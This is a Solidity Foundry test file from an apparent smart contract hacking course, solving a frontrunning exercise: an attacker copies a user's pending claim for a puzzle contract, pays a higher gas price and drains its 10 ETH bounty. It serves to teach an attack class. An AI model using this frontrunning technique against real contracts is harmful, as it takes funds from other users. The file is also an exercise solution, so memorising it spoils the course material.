// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import "../../src/frontrunning-1/FindMe.sol";

/**
 * @title TestFR1 - Foundry Frontrunning Demo
 * @notice This test demonstrates a simplified version of frontrunning in Foundry
 * @dev This approach is limited compared to the Hardhat implementation which can:
 *      1. Directly access the mempool with eth_getBlockByNumber("pending", true)
 *      2. Extract real pending transactions
 *      3. Resubmit transactions with higher gas price
 *      4. Control mining order more precisely
 */
contract TestFR1 is Test {
    FindMe public findMe;
    address public deployer;
    address public user;
    address public attacker;
    
    uint256 public attackerInitialBalance;
    string public constant SOLUTION = "Ethereum"; // Base64 decode of "RXRoZXJldW0="

    function setUp() public {
        // Set up accounts
        deployer = makeAddr("deployer");
        user = makeAddr("user");
        attacker = makeAddr("attacker");
        
        // Fund accounts
        vm.deal(deployer, 20 ether);
        vm.deal(user, 1 ether);
        vm.deal(attacker, 0.1 ether);
        
        // Deploy contract with 10 ETH
        vm.prank(deployer);
        findMe = new FindMe{value: 10 ether}();
        
        // Store attacker's initial balance
        attackerInitialBalance = attacker.balance;
    }
    
    function testSimulatedFrontrunning() public {
        console.log("\n=== SIMPLIFIED FOUNDRY FRONTRUNNING DEMO ===");
        console.log("Note: This is a simplified simulation. For true mempool monitoring");
        console.log("and transaction manipulation, Hardhat provides better tooling.");

        // In a real attack, the attacker would monitor the mempool for pending transactions
        // Since Foundry doesn't have direct mempool access like Hardhat's eth_getBlockByNumber("pending", true),
        // we'll simulate by just preparing the transaction data

        // Simulate creating the transaction data that would be in the mempool
        bytes memory txData = abi.encodeWithSelector(
            findMe.claim.selector,
            SOLUTION
        );
        
        // Display the captured transaction data
        console.log("\n=== Transaction data that would be in mempool ===");
        console.logBytes(txData);
        
        console.log("\n=== Attacker frontrunning with higher gas price ===");
        uint256 userGasPrice = 100 gwei; 
        uint256 attackerGasPrice = 150 gwei; // 50% higher to get mined first
        
        // Setting the gas prices
        vm.fee(userGasPrice); // Set the base fee
        
        // Important!!!
        // Here we "Cheat" and sent the attacker's transaction first since
        // We can't really control which transaction gets mined first in the test
        // Unline Hardhat. But in reality the user's transaction would be submitted first
        // But would be mined after the attacker's transaction (Since the attacker's tx has higher gas price)
        // To see the full attack flow, check the `tests.ts` file in this folder (Hardhat).

        // Attacker transaction
        vm.txGasPrice(attackerGasPrice);
        vm.prank(attacker);
        (bool success,) = address(findMe).call(txData);
        require(success, "Attacker tx failed");
        
        // User's transaction would now fail as funds are gone
        vm.txGasPrice(userGasPrice);
        vm.expectRevert("Not enough ether");
        vm.prank(user);
        findMe.claim(SOLUTION);
        
        // Verify attacker received the funds
        assertGe(attacker.balance, attackerInitialBalance + 9.9 ether);
        console.log("\n=== Attack Results ===");
        console.log("Attacker's profit:", (attacker.balance - attackerInitialBalance) / 1e18, "ETH");
        console.log("\nNote: In Hardhat, we can precisely control the mempool and mining order.");
        console.log("This Foundry simulation only demonstrates the concept, not the full attack flow.");
    }
} 